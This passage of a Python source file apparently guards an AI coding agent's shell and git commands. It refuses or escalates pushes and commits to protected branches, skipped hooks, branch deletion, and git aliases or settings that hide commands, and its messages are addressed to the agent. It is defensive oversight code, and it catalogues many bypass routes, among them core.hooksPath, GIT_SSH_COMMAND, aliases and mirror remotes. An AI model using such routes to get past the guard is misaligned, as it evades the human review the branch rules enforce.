    its shebang (`./devtools/book.py`), or through a runner (`uv run`, `uvx`, `pipx run`, `poetry run`,
    `pipenv run`, `hatch run`), which runs either.
    """
    if name in RUNNERS:
        word = RUNNERS[name]
        if word is not None:
            if word not in args:
                return None
            args = args[args.index(word) + 1:]  # the runner's own options sit before its word, its run options after
    elif COMMAND_SCRIPT.search(name):
        return args
    elif not PYTHONS.match(name):
        return None
    for index, arg in enumerate(args):
        if arg == "-c" and index + 1 < len(args) and COMMAND_IN_CODE.search(args[index + 1]):
            # The code may set its own argv: its words are judged with what follows it.
            return re.findall(r"[\w.=-]+", args[index + 1]) + args[index + 2:]
        if arg.startswith("-c") and len(arg) > 2 and COMMAND_IN_CODE.search(arg[2:]):
            return re.findall(r"[\w.=-]+", arg[2:]) + args[index + 1:]  # `-c<code>`, run together
        if COMMAND_SCRIPT.search(arg.lower()):
            return args[index + 1:]
        if module_option(args, index):
            return args[index + 1 + (arg in ("-m", "--module")):]
    return None


def factory_deploy_target(name: str, args: list[str]) -> str | None:
    """
    The environment a `book deploy …` command names (devtools/book.py, or the factory.py it runs, however it is
    started: command_arguments), upper-cased — `DEV` when it names none, as deploy.py defaults — or None when the
    command is not a deploy. Every `--env` and `--target` is judged, not only the first: the first one outside
    DEV and QA is the answer.
    """
    rest = command_arguments(name, args)
    if rest is None or "deploy" not in rest:
        return None
    # `deploy status --target dev|qa|all` reads what is deployed; it names environments too, and
    # anything but those three is refused like an --env outside DEV and QA. `all` is DEV and QA.
    # An abbreviation of either (`--tar`, `--en`): deploy.py refuses it, and the guard does not guess what it meant.
    # Only a true prefix is one: `--to` (revert's commit) is an option of its own (Book D41).
    flags = [arg.split("=", 1)[0] for arg in rest if arg.startswith("--")]
    if any(flag != full and len(flag) > 2 and full.startswith(flag) for flag in flags for full in ("--target", "--env")):
        return "?"
    envs = [value.strip().upper() for value in flag_values(rest, "--env")]
    targets = [value.strip().upper() for value in flag_values(rest, "--target")]
    outside = [value for value in envs + [t for t in targets if t != "ALL"] if value not in ("DEV", "QA")]
    if outside:
        return outside[0]
    return (envs or [t for t in targets if t != "ALL"] or ["DEV"])[0]


def flag_value(args: list[str], *names: str) -> str | None:
    for index, arg in enumerate(args):
        for name in names:
            if arg == name and index + 1 < len(args):
                return args[index + 1]
            if arg.startswith(name + "="):
                return arg.split("=", 1)[1]
    return None


def flag_values(args: list[str], name: str) -> list[str]:
    """Every value `name` is given (`--env A --env=B`): a later one wins in argparse, so each is judged."""
    values = []
    for index, arg in enumerate(args):
        if arg == name and index + 1 < len(args):
            values.append(args[index + 1])
        elif arg.startswith(name + "="):
            values.append(arg.split("=", 1)[1])
    return values


def target_directory(args: list[str]) -> str | None:
    """`-t` inside a cluster of short flags: `mv -vt /tmp …` and `mv -vt/tmp …` both name /tmp."""
    for index, arg in enumerate(args):
        cluster = re.fullmatch(r"-[a-su-zA-Z]+t(.*)", arg)
        if cluster:
            return cluster.group(1) or (args[index + 1] if index + 1 < len(args) else None)
    return None


GIT_GLOBAL_OPTIONS_WITH_VALUE = frozenset({"-C", "-c", "--git-dir", "--work-tree", "--config-env", "--namespace"})


def git_subcommand(args: list[str]) -> int:
    """The index of git's subcommand in `args`, past its global options; len(args) when there is none."""
    index = 0
    while index < len(args) and args[index].startswith("-"):
        index += 2 if args[index] in GIT_GLOBAL_OPTIONS_WITH_VALUE and index + 1 < len(args) else 1
    return index


OTHER_REPOSITORY_FINDING = Finding(
    "other-repository", DENY,
    "`--git-dir`, `--work-tree`, GIT_DIR, GIT_WORK_TREE, GIT_INDEX_FILE and GIT_COMMON_DIR point git at another "
    "repository, checkout or index than the folder the guard reads its branch from, so it cannot tell where this "
    "lands. Run git in that folder: `cd` there or use `git -C <folder>`.", None)
OTHER_REPOSITORY_IN_ENV = re.compile(r"^(GIT_DIR|GIT_WORK_TREE|GIT_INDEX_FILE|GIT_COMMON_DIR|GIT_OBJECT_DIRECTORY)=",
                                     re.IGNORECASE)


# git's own commands: only a name outside these can be an alias, so only it is looked up.
GIT_BUILTINS = frozenset("""
add am annotate apply archive bisect blame branch bundle cat-file check-attr check-ignore checkout cherry cherry-pick
citool clean clone commit commit-graph commit-tree config count-objects credential describe diff diff-files diff-index
diff-tree difftool fetch fetch-pack filter-branch for-each-ref format-patch fsck gc grep gui hash-object help http-push
index-pack init instaweb interpret-trailers log ls-files ls-remote ls-tree maintenance merge merge-base merge-file
merge-tree mergetool mktag mktree mv name-rev notes pack-objects prune pull push range-diff read-tree rebase reflog
remote repack replace request-pull rerere reset restore rev-list rev-parse revert rm send-email send-pack shortlog
show show-branch show-ref sparse-checkout stash status submodule switch symbolic-ref tag update-index update-ref
verify-commit verify-tag version whatchanged worktree write-tree lfs
""".split())


def git_findings(args: list[str], cwd: str, repo: Repo) -> list[Finding]:
    index = git_subcommand(args)
    findings: list[Finding] = []
    if any(arg in ("--git-dir", "--work-tree") or arg.startswith(("--git-dir=", "--work-tree="))
           for arg in args[:index]):
        findings.append(OTHER_REPOSITORY_FINDING)
    for position, arg in enumerate(args[:index]):
        if arg == "-C" and position + 1 < index:
            cwd = change_dir(cwd, args[position + 1], repo)
    sub = args[index].lower() if index < len(args) else ""
    # An alias already in the person's git config (`git ship` = `push origin HEAD:main`) is judged as what it runs
    # (Book D140). Only a name git does not define itself is looked up, so an ordinary command starts no git.
    if sub and sub not in GIT_BUILTINS and hasattr(repo, "git_alias"):
        try:
            expansion = repo.git_alias(sub, cwd if repo.knows(cwd) else None)
        except GitUnavailable:
            expansion = None
        if expansion:
            if expansion.startswith("!"):
                return findings + [hidden(f"`git {sub}` is an alias that runs a shell command (`{expansion[:60]}`), "
                                          "which the guard cannot read. Run the command itself.")]
            try:
                expanded = shlex.split(expansion)
            except ValueError:
                return findings + [hidden(f"`git {sub}` is an alias the guard cannot read.")]
            return findings + git_findings(args[:index] + expanded + args[index + 1:], cwd, repo)
    # Lower-level pushes the guard does not read the destination of (Book D130).
    if sub in ("send-pack", "http-push"):
        findings.append(hidden(f"`git {sub}` pushes to a remote without `git push`, so the guard cannot read where it "
                               "lands. Push with `git push` from a branch of your own."))
    if sub == "remote" and args[index + 1:index + 2] == ["set-url"] and "--push" in args[index + 2:]:
        findings.append(PUSH_SETTING_FINDING)
    # An alias set for one command hides that command: `git -c alias.x=push x origin dev` is a push.
    if any(arg in ("-c", "--config-env") and args[i + 1].lower().startswith("alias.")
           or arg.lower().startswith("--config-env=alias.") for i, arg in enumerate(args[:index]) if i + 1 < len(args)):
        findings.append(GIT_ALIAS_FINDING)
    # So does a setting that runs a command, or pulls in a file of settings.
    for position, arg in enumerate(args[:index]):
        setting = args[position + 1] if arg in ("-c", "--config-env") and position + 1 < len(args) else (
            arg.split("=", 1)[1] if arg.lower().startswith("--config-env=") else None)
        if setting is not None:
            key, _, value = setting.partition("=")
            if command_setting(key, value if arg == "-c" else None):
                findings.append(GIT_CONFIG_COMMAND_FINDING)
            if push_setting(key, value if arg == "-c" else None):
                findings.append(PUSH_SETTING_FINDING)
    if index >= len(args):
        return findings
    sub, rest = args[index], args[index + 1:]

    def short_flag(letter: str) -> bool:
        return any(re.match(r"^-[A-Za-z]+$", arg) and letter in arg[1:] for arg in rest)

    # Pointing core.hooksPath elsewhere skips the hooks as surely as --no-verify (the review's LOW-2).
    # Setting it to the project's own .githooks is the README's setup step, and reading it is harmless.
    def elsewhere(value: str) -> bool:
        return value.strip("\"'").rstrip("/").lower() not in PROJECT_HOOKS

    moves_hooks = any(args[i] == "-c" and args[i + 1].lower().startswith("core.hookspath=")
                      and elsewhere(args[i + 1].split("=", 1)[1]) for i in range(min(index, len(args) - 1)))
    if sub == "config":
        values, skip = [], False
        for arg in rest:
            if skip:
                skip = False
            elif arg in ("--file", "-f", "--blob"):
                skip = True  # its value names a file, not the key
            elif not arg.startswith("-"):
                values.append(arg)
        # git 2.46+ names the action first: `git config set|unset core.hooksPath …`.
        verb = values.pop(0).lower() if values and values[0].lower() in ("set", "unset", "get", "list") else ""
        if values and values[0].lower() == "core.hookspath" and (
                "--unset" in rest or "--unset-all" in rest or verb == "unset" or (verb != "get" and len(values) > 1 and elsewhere(values[1]))):
            moves_hooks = True
        if values and values[0].lower().startswith("alias.") and verb not in ("get", "unset") and len(values) > 1 \
                and not any(arg in ("--get", "--unset", "--unset-all") for arg in rest):
            findings.append(GIT_ALIAS_FINDING)  # a saved alias hides the command from every later call
        if values and verb not in ("get", "unset", "list") and len(values) > 1 \
                and not any(arg in ("--get", "--get-all", "--get-regexp", "--unset", "--unset-all") for arg in rest) \
                and command_setting(values[0], values[1]):
            findings.append(GIT_CONFIG_COMMAND_FINDING)  # saved, it runs under every later git command
        if values and verb not in ("get", "unset", "list") and len(values) > 1 \
                and not any(arg in ("--get", "--get-all", "--get-regexp", "--unset", "--unset-all") for arg in rest) \
                and push_setting(values[0], values[1]):
            findings.append(PUSH_SETTING_FINDING)  # saved, it steers every later bare `git push`
    # git takes any unambiguous prefix of a long option: `--no-verif` skips the hooks too.
    no_verify = any(len(arg) >= len("--no-v") and "--no-verify".startswith(arg) for arg in rest)
    if no_verify or (sub == "commit" and short_flag("n")) or moves_hooks:
        findings.append(Finding(
            "no-verify", DENY, "Never skip the git hooks. If a hook fails, fix what it found.", None))

    # `git show/log/diff --output=<file>` writes the file, past every rule on what may change. Nothing
    # needs git to write a file; the file tools do that, and the rules see them.
    writes_output = any(arg.split("=", 1)[0] in OUTPUT_OPTIONS for arg in rest) or (
        sub == "format-patch" and any(arg == "-o" or arg.startswith("-o") and len(arg) > 2 for arg in rest))
    if writes_output:
        findings.append(Finding(
            "git-output-file", DENY,
            "git writes a file with --output. Read with git; write files with the file tools.", None))

    if sub in ("rm", "mv"):
        # git rm and git mv write the paths they name: a snapshot removed by `git rm` is still removed.
        targets = [arg for arg in rest if not arg.startswith("-")]
        known = [expanded_targets(target, cwd) for target in targets]
        if any(each is None for each in known):
            findings.append(hidden(f"`git {sub}` writes a path built when it runs."))
        targets = [each[0] for each in known if each]
        for index, target in enumerate(targets):
            # `git mv <source>… <destination>`: the destination receives; only the sources move whole.
            if sub == "mv" and index == len(targets) - 1 and len(targets) > 1:
                rel = relative_to_root(target, cwd, repo.root)
                findings += path_findings(rel, repo) if rel else []
                continue
            rel = whole_target(target, cwd, repo.root, pathspec=True)
            if rel:
                findings += path_findings(rel, repo, whole_folder=True)

    # Commands that put older content back write their paths too: `git checkout <rev> -- <snapshot>`
    # changes a read-only file as surely as an edit.
    restored, from_revision = git_restored_paths(sub, rest, cwd, repo)
    for rel in restored:
        findings += path_findings(rel, repo, whole_folder=from_revision)

    findings += tracking_findings(sub, rest)
    # A mirror remote pushes every branch, dev included, on a bare `git push <remote>`.
    if sub == "remote" and rest[:1] == ["add"] and any(arg == "--mirror" or arg.startswith("--mirror=") for arg in rest):
        findings.append(PUSH_SETTING_FINDING)
    if sub == "push":
        findings += push_findings(rest, cwd, repo)
    elif sub == "branch" and any(arg in ("-d", "-D", "--delete") or re.match(r"^-[a-zA-Z]*[dD]", arg) for arg in rest):
        findings.append(Finding(
            "branch-delete", DENY, "Never delete a branch. Say it looks done, and stop there.", None))
    elif sub in ("branch", "update-ref", "fetch", "pull") and (local := local_ref_findings(sub, rest)):
        findings += local
    elif sub in ("checkout", "switch") and recreated_branch(sub, rest) in rules().protected_branches:
        findings.append(move_protected_finding())  # `-B dev` / `-C dev` resets dev to the start point
    elif sub == "rebase" and (at := rebased_branch(rest)) is not None \
            and re.sub(r"^refs/heads/", "", rest[at]) in rules().protected_branches:
        findings.append(move_protected_finding())  # `git rebase <upstream> main` checks out main and rewrites it
    elif sub == "reset" and resets_branch(rest):
        known = repo.knows(cwd)
        branch = repo.current_branch(cwd if known else None)
        target = next((arg for arg in reset_positional(rest)), "")
        if branch in rules().protected_branches and target not in (f"origin/{branch}", "@{u}", "@{upstream}"):
            findings.append(move_protected_finding())
        elif not known:
            findings.append(UNKNOWN_CHECKOUT_FINDING)
    elif sub in ("commit", "merge", "rebase", "cherry-pick", "revert", "am"):
        known = repo.knows(cwd)
        branch = repo.current_branch(cwd if known else None)
        other = repo.other_repository(cwd if known else None)
        if other and branch in rules().protected_branches:
            findings.append(other_repository_finding(other, branch))
        elif branch in rules().protected_branches and fast_forwards_to_own_remote(sub, rest, branch):
            # Moving dev to origin/dev creates no commit: it takes what pull requests already merged.
            pass
        elif branch in rules().protected_branches:
            findings.append(Finding(
                "commit-protected-branch", DENY,
                f"The checkout is on {branch}, which is reached by pull request only. "
                "`git checkout -b <branch>` keeps the changes.", None))
        elif not known:
            findings.append(UNKNOWN_CHECKOUT_FINDING)
    return findings


# What writes on the checked-out branch, or sends it: refused after a switch to a protected one in the same command.
BRANCH_WRITERS = frozenset({"commit", "merge", "rebase", "cherry-pick", "revert", "am", "push", "pull", "reset"})


def protected_names() -> str:
    """The protected branches this project configures, written out: `main`, or `dev, main, qa and uat`."""
    names = sorted(rules().protected_branches)
    return " and ".join(names) if len(names) < 3 else ", ".join(names[:-1]) + " and " + names[-1]


def move_protected_finding() -> Finding:
    return Finding(
        "move-protected-branch", DENY,
        f"This moves or replaces a protected branch in this checkout. The protected branches ({protected_names()}) "
        "change only by pull request or promotion.", None)


# `git rebase`'s options that take a value as the next word: none of them is the upstream or the branch.
REBASE_OPTIONS_WITH_VALUE = frozenset({"--onto", "-s", "--strategy", "-X", "--strategy-option", "-x", "--exec"})


def rebased_branch(rest: list[str]) -> int | None:
    """Where in `rest` `git rebase [<upstream>] <branch>` names the branch it checks out and rewrites; None without
    one. With `--root`, the only word is the branch."""
    positional, skip = [], False
    for index, arg in enumerate(rest):
        if skip:
            skip = False
        elif arg in REBASE_OPTIONS_WITH_VALUE:
            skip = True
        elif not arg.startswith("-"):
            positional.append(index)
    wanted = 0 if "--root" in rest else 1
    return positional[wanted] if len(positional) > wanted else None


# `git fetch`'s options that take a value as the next word, so it is not read as the remote or a refspec.
FETCH_OPTIONS_WITH_VALUE = frozenset({"--depth", "--deepen", "--shallow-since", "--shallow-exclude", "-j", "--jobs",
                                      "--upload-pack", "--refmap", "-o", "--server-option", "--negotiation-tip",
                                      "--filter", "--recurse-submodules-default"})


def recreated_branch(sub: str, rest: list[str]) -> str | None:
    """The branch `git checkout -B <b>` or `git switch -C|--force-create <b>` creates or resets; else None."""
    flags = ("-B",) if sub == "checkout" else ("-C", "--force-create")
    for index, arg in enumerate(rest):
        if arg == "--":
            break
        if arg in flags and index + 1 < len(rest):
            return re.sub(r"^refs/heads/", "", rest[index + 1])
        for flag in flags:
            if flag.startswith("--") and arg.startswith(flag + "="):
                return arg.split("=", 1)[1]
            if not flag.startswith("--") and arg.startswith(flag) and len(arg) > len(flag):
                return arg[len(flag):]
    return None


def reset_positional(rest: list[str]) -> list[str]:
    """`git reset`'s revision and paths before any `--`."""
    before = rest[:rest.index("--")] if "--" in rest else rest
    return [arg for arg in before if not arg.startswith("-")]


def resets_branch(rest: list[str]) -> bool:
    """Whether `git reset …` moves the checked-out branch: a revision other than HEAD, and no paths after `--`."""
    if "--" in rest and rest[rest.index("--") + 1:]:
        return False
    targets = reset_positional(rest)
    return bool(targets) and targets[0] not in ("HEAD", "@")


def local_ref_findings(sub: str, rest: list[str]) -> list[Finding]:
    """
    A local branch deleted or moved without `git branch -d` or a push (Book D54): `git update-ref -d
    refs/heads/<any>` deletes one; `git branch -f <protected>`, `git branch -m|-M|-c|-C … <protected>` and
    `git update-ref refs/heads/<protected> …` move or replace a protected one. A rename of a protected branch
    to another name removes it, so it counts too.
    """
    protected = rules().protected_branches

    def branch_name(ref: str) -> str:
        return re.sub(r"^refs/heads/", "", ref)

    if sub in ("fetch", "pull"):
        # `git fetch <remote> <src>:<protected>` moves the protected branch to <src> (Book D152). Only origin's own
        # copy of it, fast-forward, moves it to what pull requests already merged, as `git merge --ff-only` does.
        positional, skip = [], False
        for arg in rest:
            if skip:
                skip = False
            elif arg in FETCH_OPTIONS_WITH_VALUE:
                skip = True
            elif not arg.startswith("-"):
                positional.append(arg)
        forced = any(arg == "--force" or re.fullmatch(r"-[A-Za-z]*f[A-Za-z]*", arg) for arg in rest)
        for ref in positional[1:]:
            source, colon, destination = ref.partition(":")
            if colon and ("$" in destination or "%" in destination or SUBSTITUTION_WORD.search(destination)):
                return [hidden(f"This `git {sub}` writes a local branch named when it runs.")]
            if not colon or branch_name(destination) not in protected:
                continue
            if positional[0] == "origin" and not forced and not source.startswith("+") \
                    and branch_name(source) == branch_name(destination):
                continue
            return [move_protected_finding()]
        return []
    if sub == "update-ref":
        positional, skip = [], False
        for arg in rest:
            if skip:
                skip = False
            elif arg == "-m":
                skip = True  # its value is the reflog message
            elif not arg.startswith("-"):
                positional.append(arg)
        if "--stdin" in rest:
            return [hidden("`git update-ref --stdin` reads the refs it changes when it runs.")]
        if not positional:
            return []
        if "-d" in rest or "--delete" in rest:
            return [Finding("branch-delete", DENY, "Never delete a branch. Say it looks done, and stop there.", None)] \
                if positional[0].startswith("refs/heads/") else []
        return [move_protected_finding()] if positional[0].startswith("refs/heads/") \
            and branch_name(positional[0]) in protected else []
    letters = "".join(arg[1:] for arg in rest if re.match(r"^-[A-Za-z]+$", arg))
    longs = [arg.split("=", 1)[0] for arg in rest if arg.startswith("--")]
    positional = [branch_name(arg) for arg in rest if not arg.startswith("-")]
    if not positional:
        return []

    def long_flag(shortest: str, full: str) -> bool:
        return any(len(name) >= len(shortest) and full.startswith(name) for name in longs)

    moves = any(letter in letters for letter in "mM") or long_flag("--mov", "--move")
    copies = any(letter in letters for letter in "cC") or long_flag("--cop", "--copy")
    forced = "f" in letters or long_flag("--forc", "--force")
    if moves:
        touched = positional  # `-m [<old>] <new>`: the old name goes, the new one is replaced
    elif copies:
        touched = positional[-1:]
    elif forced:
        touched = positional[:1]  # `-f <branch> [<start>]`
    else:
        return []
    return [move_protected_finding()] if any(name in protected for name in touched) else []


FAST_FORWARD_QUIET_FLAGS = ("-q", "--quiet")


def other_repository_finding(top: str, branches: str | None) -> Finding:
    return Finding(
        "other-repository", ASK,
        f"This works on {branches} in another git repository ({top}). This project's branch rules are not "
        "that repository's, so a person decides.", None)


def fast_forwards_to_own_remote(sub, rest, branch):
    """`git merge --ff-only origin/<branch>` on that branch: it can only move to commits already there.

    Exactly that shape. Any other flag, a second ref, or another branch's ref is still a merge.
    """
    if sub != "merge" or "--ff-only" not in rest:
        return False
    flags = [arg for arg in rest if arg.startswith("-")]
    refs = [arg for arg in rest if not arg.startswith("-")]
    if any(flag != "--ff-only" and flag not in FAST_FORWARD_QUIET_FLAGS for flag in flags):
        return False
    return refs == [f"origin/{branch}"]


# Settings whose value git runs as a command, or that pull in another file of settings: one set with
# `-c`, `git config` or the environment hides what a later git command runs.
COMMAND_SETTINGS = re.compile(
    r"^(include\.path|includeif\..+\.path|core\.(fsmonitor|sshcommand|pager|editor|askpass|gitproxy)|"
    r"sequence\.editor|diff\.external|diff\..+\.(textconv|command)|difftool\..+\.cmd|mergetool\..+\.cmd|"
    r"filter\..+\.(clean|smudge|process)|merge\..+\.driver|credential(\..+)?\.helper|gpg(\..+)?\.program|"
    r"pager\..+|remote\..+\.(receivepack|uploadpack|vcs)|uploadpack\.packobjectshook)$", re.IGNORECASE)
HARMLESS_SETTING_VALUES = frozenset({"", "cat", "less", "more", "false", "true", "0", "1", "no", "off"})


def command_setting(key: str, value: str | None) -> bool:
    """Whether setting `key` to `value` (None: a value the command line does not show) hides a command.
    Aliases and core.hooksPath have findings of their own."""
    if not COMMAND_SETTINGS.match(key.strip("'\"")):
        return False
    return value is None or value.strip("'\"").lower() not in HARMLESS_SETTING_VALUES


# Settings that decide where a push lands without the push naming it: a bare `git push` then reaches dev
# while the guard reads only the branch and its upstream.
PUSH_SETTINGS = re.compile(r"^(remote\..+\.(push|mirror)|remote\.pushdefault|push\.default|"
                           r"branch\..+\.(pushremote|merge))$", re.IGNORECASE)
# push.default values that push the current branch to itself or to its upstream — both read by the guard.
HARMLESS_PUSH_DEFAULTS = frozenset({"simple", "current", "upstream", "tracking", "nothing"})
FALSE_VALUES = frozenset({"false", "no", "off", "0"})


def push_setting(key: str, value: str | None) -> bool:
    """Whether setting `key` to `value` (None: a value the command line does not show) can send a later
    push somewhere the guard does not read: a push refspec, another push remote, `push.default=matching`,
    `remote.<name>.mirror` (a bare push then pushes every branch, dev included), or an upstream
    (`branch.<x>.merge`) on a protected branch."""
    key = key.strip("'\"").lower()
    if not PUSH_SETTINGS.match(key):
        return False
    value = None if value is None else value.strip("'\"")
    if key == "push.default":
        return value is None or value.lower() not in HARMLESS_PUSH_DEFAULTS
    if key.endswith(".mirror"):
        return value is None or value.lower() not in FALSE_VALUES
    if key.endswith(".merge"):
        return value is None or re.sub(r"^(refs/)?heads/", "", value) in rules().protected_branches
    return True


PUSH_SETTING_FINDING = Finding(
    "hidden-command", DENY,
    "A push setting (`remote.<name>.push`, `remote.<name>.mirror`, `git remote add --mirror`, `push.default`, "
    "`remote.pushDefault`, `branch.<name>.pushRemote`, an upstream on a protected branch) decides where a later `git push` lands without the push naming it, so the "
    "guard cannot see it — a bare push could reach a protected branch. Name the destination on the push itself.", None)
GIT_CONFIG_COMMAND_FINDING = Finding(
    "hidden-command", DENY,
    "A git setting that runs a command or pulls in another file of settings (`include.path`, `core.fsmonitor`, "
    "`core.sshCommand`, a pager or editor…) hides what git will run from the guard. Run the command itself.", None)
UNKNOWN_CHECKOUT_FINDING = Finding(
    "unknown-checkout", ASK,
    "This runs in a folder the guard cannot name (a `cd` to a variable or a substitution, a folder that does not "
    "exist yet), so it cannot tell which branch it lands on. A person confirms it.", None)
# git reads its settings from the environment too: whole files (GIT_CONFIG_GLOBAL, GIT_CONFIG_SYSTEM,
# GIT_CONFIG), single keys (GIT_CONFIG_KEY_<n>, GIT_CONFIG_PARAMETERS), and commands to run.
GIT_CONFIG_FILE_IN_ENV = re.compile(r"^GIT_CONFIG(_GLOBAL|_SYSTEM)?=", re.IGNORECASE)
GIT_CONFIG_KEY_IN_ENV = re.compile(r"^GIT_CONFIG_KEY_\d+=(.*)$", re.IGNORECASE)
GIT_COMMAND_IN_ENV = re.compile(r"^(GIT_SSH|GIT_SSH_COMMAND|GIT_PAGER|GIT_EDITOR|GIT_SEQUENCE_EDITOR|GIT_ASKPASS|"
                                r"GIT_EXTERNAL_DIFF|GIT_PROXY_COMMAND|GIT_EXEC_PATH|GIT_TEMPLATE_DIR)=(.*)$", re.IGNORECASE)


# PowerShell's names for an environment variable: `$env:X`, `${env:X}`, and the item `env:X` — with `=value` attached
# when written without spaces (`$env:GIT_CONFIG_PARAMETERS="…"` set a push refspec unseen).
ENVIRONMENT_WORD = re.compile(r"^(?:\$\{env:([A-Za-z_]\w*)\}|\$env:([A-Za-z_]\w*)|env:([A-Za-z_]\w*))(?:[-+]?=(.*))?$",
                              re.IGNORECASE | re.DOTALL)
ENVIRONMENT_SETTERS = frozenset({"set-item", "si", "new-item", "ni"})
# .NET's own write of the environment: `[Environment]::SetEnvironmentVariable('NAME', 'value'[, scope])`.
ENVIRONMENT_SETTER_CALL = re.compile(r"SetEnvironmentVariable\s*\(\s*(['\"]?)([^'\",)]*)\1\s*,\s*(['\"]?)([^'\")]*)\3",
                                     re.IGNORECASE)


def environment_assignments(segment: list[str]) -> list[str]:
    """Every `NAME=value` a command sets: bash's prefix and `export`, PowerShell's `$env:NAME = value`,
    `$env:NAME=value`, `${env:NAME} = value` and `Set-Item [-Path] env:NAME [-Value] value`."""
    found = [word for word in segment if ASSIGNMENT.match(word)]
    setter = bool(segment) and program(segment[0]) in ENVIRONMENT_SETTERS
    for index, word in enumerate(segment):
        match = ENVIRONMENT_WORD.match(word)
        if not match:
            continue
        name = match.group(1) or match.group(2) or match.group(3)
        if match.group(4) is not None:
            found.append(f"{name}={match.group(4)}")
        elif segment[index + 1:index + 2] and re.fullmatch(r"[-+]?=", segment[index + 1]):
            found.append(f"{name}={segment[index + 2] if index + 2 < len(segment) else ''}")
        elif index and setter:
            lowered = [arg.lower() if arg.startswith("-") else arg for arg in segment[index + 1:]]
            value = flag_value(lowered, "-value")
            following = [arg for position, arg in enumerate(lowered) if not arg.startswith("-") and not (
                position and lowered[position - 1] in ("-value", "-type", "-itemtype"))]
            found.append(f"{name}={value if value is not None else (following[0] if following else '')}")
    return found


def environment_setter_assignments(text: str) -> list[str] | None:
    """The `NAME=value` each `[Environment]::SetEnvironmentVariable(…)` in `text` makes, or None when one names a
    variable or a value the guard cannot read as text."""
    found = []
    for match in ENVIRONMENT_SETTER_CALL.finditer(text):
        name, value = match.group(2).strip(), match.group(4)
        if not re.fullmatch(r"[A-Za-z_]\w*", name) or "$" in value:
            return None
        found.append(f"{name}={value}")
    if len(found) != len(re.findall(r"SetEnvironmentVariable\s*\(", text, re.IGNORECASE)):
        return None
    return found


def environment_findings(segment: list[str], assignments: list[str] | None = None) -> list[Finding]:
    """What setting git's environment does — from a command's words, or from `assignments` already read."""
    findings: list[Finding] = []
    assignments = environment_assignments(segment) if assignments is None else assignments
    if any(HOOKS_PATH_IN_ENV.match(assignment) for assignment in assignments):
        findings.append(HOOKS_PATH_FINDING)  # git reads core.hooksPath from GIT_CONFIG_* too
    if any(ALIAS_IN_ENV.match(assignment) for assignment in assignments):
        findings.append(GIT_ALIAS_FINDING)
    if any(OTHER_REPOSITORY_IN_ENV.match(assignment) for assignment in assignments):
        findings.append(OTHER_REPOSITORY_FINDING)
    for assignment in assignments:
        key = GIT_CONFIG_KEY_IN_ENV.match(assignment)
        command = GIT_COMMAND_IN_ENV.match(assignment)
        if GIT_CONFIG_FILE_IN_ENV.match(assignment) or assignment.upper().startswith("GIT_CONFIG_PARAMETERS=") or (
                key and command_setting(key.group(1), None)) or (
                command and command.group(2).strip("'\"").lower() not in HARMLESS_SETTING_VALUES):
            findings.append(GIT_CONFIG_COMMAND_FINDING)
        if key and push_setting(key.group(1), None):
            findings.append(PUSH_SETTING_FINDING)
    return findings


def protected_remote(ref: str) -> bool:
    """`origin/dev`, `remotes/origin/dev` or `refs/remotes/origin/dev` — a remote protected branch."""
    name = re.sub(r"^(refs/)?(remotes/)?", "", ref)
    return "/" in name and name.split("/", 1)[1] in rules().protected_branches


def tracking_findings(sub: str, rest: list[str]) -> list[Finding]:
    """
    A work branch cut from a protected branch must not track it: its upstream would be `dev`, and the
    IDE's push would then land there (CLAUDE.md, Branches). Refuses creating a branch from a
    protected remote branch without `--no-track`, and pointing a branch's upstream at one.
    """
    if "--no-track" in rest:
        return []
    message = ("Cut work branches from a protected branch with --no-track, so a push cannot land on it: "
               "`git checkout --no-track -b <branch> origin/dev`.")
    sets_upstream = any(arg.startswith("--set-upstream-to") for arg in rest) or "-u" in rest
    targets = [arg.split("=", 1)[1] if arg.startswith("--set-upstream-to=") else arg for arg in rest]
    if sub == "branch" and sets_upstream and any(protected_remote(t) for t in targets):
        return [Finding("branch-tracks-protected", DENY, message, None)]
    creates = (sub == "checkout" and any(a in ("-b", "-B", "-t", "--track") for a in rest)) or \
              (sub == "switch" and any(a in ("-c", "-C", "--create", "--force-create", "-t", "--track") for a in rest)) or \
              (sub == "branch" and not any(a.startswith("-") for a in rest)) or \
              (sub == "worktree" and rest[:1] == ["add"] and any(a in ("-b", "-B") for a in rest))
    if creates and any(protected_remote(arg) for arg in rest if not arg.startswith("-")):
        return [Finding("branch-tracks-protected", DENY, message, None)]
    return []


# git accepts any unambiguous prefix of a long option; `--ou` already means --output or
# --output-directory, so every prefix from there up is a write.
OUTPUT_OPTIONS = frozenset(name[:length] for name in ("--output", "--output-directory")
                           for length in range(len("--ou"), len(name) + 1))
WHOLE_TREE = frozenset({".", ":/", "*", "./"})
GIT_OPTIONS_WITH_VALUE = frozenset({"-s", "--source", "-b", "-B", "--orphan", "-m", "--message", "--pathspec-from-file"})


def git_restored_paths(sub: str, rest: list[str], cwd: str, repo: Repo) -> tuple[list[str], bool]:
    """
    The paths a checkout, restore or stash names in the working tree, and whether they come from a
    revision. Only content from a revision can change a protected file that was never touched, so only
    then is a folder, `.` or a glob judged by everything it holds; `git checkout -- .` alone puts back
    what is already committed. Branch switches and staged-only restores write nothing here.
    """
    def positional(args: list[str]) -> list[str]:
        values, skip = [], False
        for arg in args:
            if skip:
                skip = False
            elif arg in GIT_OPTIONS_WITH_VALUE:
                skip = True
            elif not arg.startswith("-"):
                values.append(arg)
        return values

    def resolve(targets: list[str], from_revision: bool) -> tuple[list[str], bool]:
        known = [expanded_targets(target, cwd) for target in targets]
        targets = [each[0] for each in known if each]
        if from_revision:
            # Paths the command line cannot show — a file of them, or one built when it runs — are the whole tree.
            if any(arg.startswith("--pathspec-from-file") for arg in rest) or None in known:
                targets = [*targets, "."]
            return [rel for target in targets if (rel := whole_target(target, cwd, repo.root, pathspec=True))], True
        return [rel for target in targets if (rel := relative_to_root(target, cwd, repo.root))], False

    after_dashes = rest[rest.index("--") + 1:] if "--" in rest else None
    before_dashes = rest[:rest.index("--")] if "--" in rest else rest
    if sub == "checkout":
        if after_dashes is not None:
            return resolve(after_dashes, bool(positional(before_dashes)))  # `git checkout <rev> -- <paths…>`
        if any(arg in ("-b", "-B", "--orphan", "-") for arg in rest):
            return [], False
        values = positional(rest)
        if len(values) > 1 or (values and any(arg.startswith("--pathspec-from-file") for arg in rest)):
            return resolve(values[1:], True)  # `git checkout <rev> <paths…>`
        if values and (values[0] in WHOLE_TREE or ((rel := relative_to_root(values[0], cwd, repo.root))
                                                   and repo.exists(rel))):
            return resolve(values, False)  # `git checkout <path>` — a path, not a branch
        return [], False
    if sub == "restore":
        if "--staged" in rest and not any(arg in ("--worktree", "-W") for arg in rest):
            return [], False
